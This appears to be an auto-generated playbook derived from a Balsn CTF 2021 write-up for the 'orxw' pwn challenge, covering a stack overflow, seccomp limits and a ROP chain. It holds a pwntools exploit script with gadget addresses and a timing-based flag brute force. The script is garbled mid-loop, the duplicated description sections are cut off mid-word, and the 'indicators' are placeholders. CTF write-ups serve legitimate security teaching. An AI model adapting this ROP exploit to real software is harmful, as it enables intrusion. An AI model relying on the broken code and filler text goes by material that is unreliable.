# orxw

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-12BF1CBF4452927B`
> Repository: nobodyisnobody/write-ups
> Original path: Balsn.CTF.2021/pwn/orxw/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Balsn.CTF.2021/pwn/orxw/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Balsn.CTF.2021
**Difficulty:** 

## Description

Orxw was a pwn challenge from Balsn CTF 2021 edition. It was a, "not so hard, not so easy" challenge, but interesting.. let's have a look to the reverse: pretty simple as you can see, the program reads up to 0x400 bytes to a 16 bytes buffer (obviously a lot too much...) then it forks. The parent process waits for the child to exits, then setup a seccomp.. The child closes all file descriptors, then setup a seccomp also.. then, they both return to the rop that we can put on stack... as the parent waits for the child to exit, the ROP we send will be executed by the child first, then it will be executed by the parent too. the child seccomp in place looks like this: basically only read, open, exit, exit_group, and openat syscalls are authorized , so no way to send, or write something... just open and read... and for the parent, the seccomp only allows write , exit ,and exit_group.. so the pa

## Concept

Orxw was a pwn challenge from Balsn CTF 2021 edition. It was a, "not so hard, not so easy" challenge, but interesting.. let's have a look to the reverse: pretty simple as you can see, the program reads up to 0x400 bytes to a 16 bytes buffer (obviously a lot too much...) then it forks. The parent process waits for the child to exits, then setup a seccomp.. The child closes all file descriptors, then setup a seccomp also.. then, they both return to the rop that we can put on stack... as the parent waits for the child to exit, the ROP we send will be executed by the child first, then it will be executed by the parent too. the child seccomp in place looks like this: basically only read, open, exit, exit_group, and openat syscalls are authorized , so no way to send, or write something... just open and read... and for the parent, the seccomp only allows write , exit ,and exit_group.. so the pa

## Objective

Reproduce the documented solution for orxw and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python, pwntools, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
gadget_add = 0x000000000040125c # add dword ptr [rbp - 0x3d], ebx ; nop ; ret
gadget_csu = 0x000000000040156a # pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
gadget_csu2 = 0x401550 # mov rdx,r14  /  mov rsi,r13 / mov edi,r12d  / call qword[r15+rbx*8] + 7 pop

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python3
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *
import time

context.update(arch="amd64", os="linux")
context.log_level = 'error'

exe = ELF('./orxw')
rop = ROP(exe)

host, port = "orxw.balsnctf.com", "19091"

gadget_add = 0x000000000040125c # add dword ptr [rbp - 0x3d], ebx ; nop ; ret
gadget_csu = 0x000000000040156a # pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
gadget_csu2 = 0x401550 # mov rdx,r14  /  mov rsi,r13 / mov edi,r12d  / call qword[r15+rbx*8] + 7 pop

def add_gadget(address, val):
  global gadget_add
  global gadget_csu
  return p64(gadget_csu)+p64(val & 0xffffffff)+p64(address+0x3d)+p64(0)*4+p64(gadget_add)

def write_string(address, data):
  l = (len(data)+3) & ~3
  m = data.ljust(l,'\x00')
  n = ''
  for i in range(l/4):
    n += add_gadget(address+(i*4), u32(m[(i*4):(i*4)+4])) 
  return n

pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
pop_rsi = 0x0000000000401571 # pop rsi ; pop r15 ; ret

bss = 0x404900

flag = 'BALSN{'
pos=len(flag)

while (pos2:			# if it takes more than 2 seconds (around 3) , then the guess was correct
			print('char found: '+chr(char))
			flag += chr(char)
			print('flag = '+flag)
			break
		char += 1
	pos+=1
```

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `Balsn.CTF.2021/pwn/orxw/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Balsn.CTF.2021/pwn/orxw/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
